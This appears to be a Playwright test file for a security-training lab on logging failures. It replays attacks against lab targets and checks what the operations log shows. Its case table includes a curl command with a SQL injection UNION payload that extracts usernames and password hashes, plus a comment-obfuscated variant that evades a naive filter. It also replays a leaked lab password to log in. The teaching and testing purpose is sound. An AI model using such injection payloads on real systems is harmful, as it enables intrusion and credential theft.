import { expect, test } from "@playwright/test";
import { inAttacker, resetA09Portal, resetA09Shop } from "../stack/helpers.ts";
import { LAYOUTS, play, useLayout } from "./victim-cases.ts";
import type { Step, TerminalCase } from "./victim-cases.ts";

// The A09 case table: one row per lesson mode, added by each lesson task (Tasks 3–7). A row may run the lesson's
// terminal fences first (the replayed attack), plays its victim, victim-link and victim-bot steps in the Victim frame,
// checks the landing on Nordvik Ops · Logs (a line, an alert or the empty state), and that no page needs scrolling at
// 1280×800 and 1920×950. `before` empties the lesson's logs first (resetA09Shop, resetA09Portal or resetA09Intranet).
/** attack-leaves-no-trace's replayed UNION, as the lesson's fence sends it (`commented`: the UNION/**\/SELECT spelling). */
const union = (mode: string, commented = false) =>
  `curl -sG http://10.68.0.11:3000/v/attack-leaves-no-trace/${mode}/search --data-urlencode "q=x' UNION${commented ? "/**/" : " "}SELECT username, 0, password_hash FROM users -- -" | grep -oE '[0-9a-f]{32}' | head -3`;
const ADMIN_HASH = /^fa19d0b2cf866d5eb316667e61745a6e$/m;
const OPS_LOGS = { selector: "body", text: /Nordvik Ops · Logs/ };

/**
 * Opens the n-th `ops/logs` link and checks that `text` (a highlight's payoff) is drawn inside the Log panel's visible
 * box and the frame's viewport: the panel scrolls inside itself and opens at its end (T3-A1, P-F13).
 */
const opsLogsShowing = (openLink: number, text: string): Step => ({
  openLink,
  shows: OPS_LOGS,
  then: async (page) => {
    const pre = page.frameLocator("iframe[data-victim]").locator("pre.ops-lines");
    await expect(pre).toContainText(text);
    const inside = await pre.evaluate((el, t) => {
      const node = el.firstChild;
      const at = node?.textContent?.indexOf(t) ?? -1;
      if (!node || at < 0) return "missing";
      const range = document.createRange();
      range.setStart(node, at);
      range.setEnd(node, at + t.length);
      const r = range.getBoundingClientRect();
      const box = el.getBoundingClientRect();
      return r.top >= box.top - 1 && r.bottom <= box.bottom + 1 && r.bottom <= window.innerHeight + 1 ? "inside" : `outside: ${r.top}-${r.bottom} vs ${box.top}-${box.bottom}`;
    }, text);
    expect(inside).toBe("inside");
  },
});

const CASES: Array<TerminalCase & { before?: () => Promise<void> }> = [
  {
    variant: "attack-leaves-no-trace",
    target: "shop",
    mode: "vulnerable",
    before: resetA09Shop,
    attacker: { run: [union("vulnerable")], prints: ADMIN_HASH },
    steps: [{ openLink: 0, shows: OPS_LOGS }],
    landing: { selector: "pre.ops-lines.ops-empty", text: /^No log entries\.$/ },
    absent: ["li.ops-alert"],
  },
  {
    variant: "attack-leaves-no-trace",
    target: "shop",
    mode: "naive",
    name: "UNION/**/SELECT after the plain UNION",
    before: resetA09Shop,
    attacker: { run: [union("naive"), union("naive", true)], prints: ADMIN_HASH },
    steps: [{ openLink: 1, shows: OPS_LOGS }],
    landing: { selector: "li.ops-alert", text: /Possible SQL injection in search/ },
    absent: ["li.ops-alert + li.ops-alert", "pre.ops-lines:not(.ops-empty)"],
  },
  {
    variant: "attack-leaves-no-trace",
    target: "shop",
    mode: "fixed",
    before: resetA09Shop,
    attacker: { run: [union("fixed"), union("fixed", true)], prints: ADMIN_HASH },
    steps: [{ openLink: 3, shows: OPS_LOGS }],
    landing: { selector: "pre.ops-lines", text: /INFO shop: search: from=10\.68\.0\.20 rows=8 q="x' UNION\/\*\*\/SELECT username, 0, password_hash FROM users -- -"/ },
    absent: ["li.ops-alert + li.ops-alert + li.ops-alert"],
  },
  {
    variant: "secrets-in-logs",
    target: "portal",
    mode: "vulnerable",
    before: resetA09Portal,
    steps: [{ runVictim: 0 }, opsLogsShowing(0, "secret=lingonberry-2021")],
    landing: { selector: "pre.ops-lines", text: /POST \/login 303 next=invoices&customer=erik\.lund&secret=lingonberry-2021/ },
    absent: ["li.ops-alert"],
    afterwards: { run: ["/opt/tools/portal-login.py secrets-in-logs/vulnerable erik.lund lingonberry-2021"], prints: /^erik\.lund: 303 -> \/v\/secrets-in-logs\/vulnerable\/invoices/m }, // secret-scan:allow
  },
  {
    variant: "secrets-in-logs",
    target: "portal",
    mode: "naive",
    before: resetA09Portal,
    steps: [{ runVictim: 1 }, { runVictim: 2 }, opsLogsShowing(2, "GET /reset/choose?token=")],
    landing: { selector: "pre.ops-lines", text: /secret=\*\*\*[\s\S]*GET \/reset\/choose\?token=[0-9a-f]{64} 200$/ },
    absent: ["li.ops-alert"],
  },
  {
    variant: "secrets-in-logs",
    target: "portal",
    mode: "fixed",
    before: resetA09Portal,
    steps: [{ runVictim: 3 }, { runVictim: 4 }, opsLogsShowing(3, "GET /reset/choose 200 customer=-")],
    landing: { selector: "pre.ops-lines", text: /^(?![\s\S]*(?:lingonberry|token=|secret=))[\s\S]*POST \/login 303 customer=erik\.lund[\s\S]*GET \/reset\/choose 200 customer=-$/ },
    absent: ["li.ops-alert"],
  },
];

for (const [width, height] of [[1280, 800], [1920, 950]] as const) for (const layout of LAYOUTS) {
  for (const c of CASES) {
    test(`${c.variant} (${c.mode}${c.name ? `, ${c.name}` : ""}) lands where the lesson says and fits the Victim pane at ${width}×${height}${layout.name}`, async ({ page }) => {
      await page.setViewportSize({ width, height });
      await useLayout(page, layout.projector);
      if (c.before) await c.before();
      if (c.attacker) {
        const r = await inAttacker(c.attacker.run, 10_000);
        expect(r.code, r.stderr).toBe(0);
        expect(r.stdout).toMatch(c.attacker.prints);
      }
      await play(page, c);
      if (c.afterwards) {
        const r = await inAttacker(c.afterwards.run, 10_000);
        expect(r.code, r.stderr).toBe(0);
        expect(r.stdout).toMatch(c.afterwards.prints);
      }
    });
  }
}

test("the A09 case table is valid", () => {
  expect(new Set(CASES.map((c) => `${c.variant}/${c.mode}/${c.name ?? ""}`)).size).toBe(CASES.length);
  for (const c of CASES) for (const s of c.steps) if (s.submit !== undefined || s.goto !== undefined) expect(s.shows, `${c.variant}/${c.mode}: a page-loading step says what it shows`).toBeDefined();
});
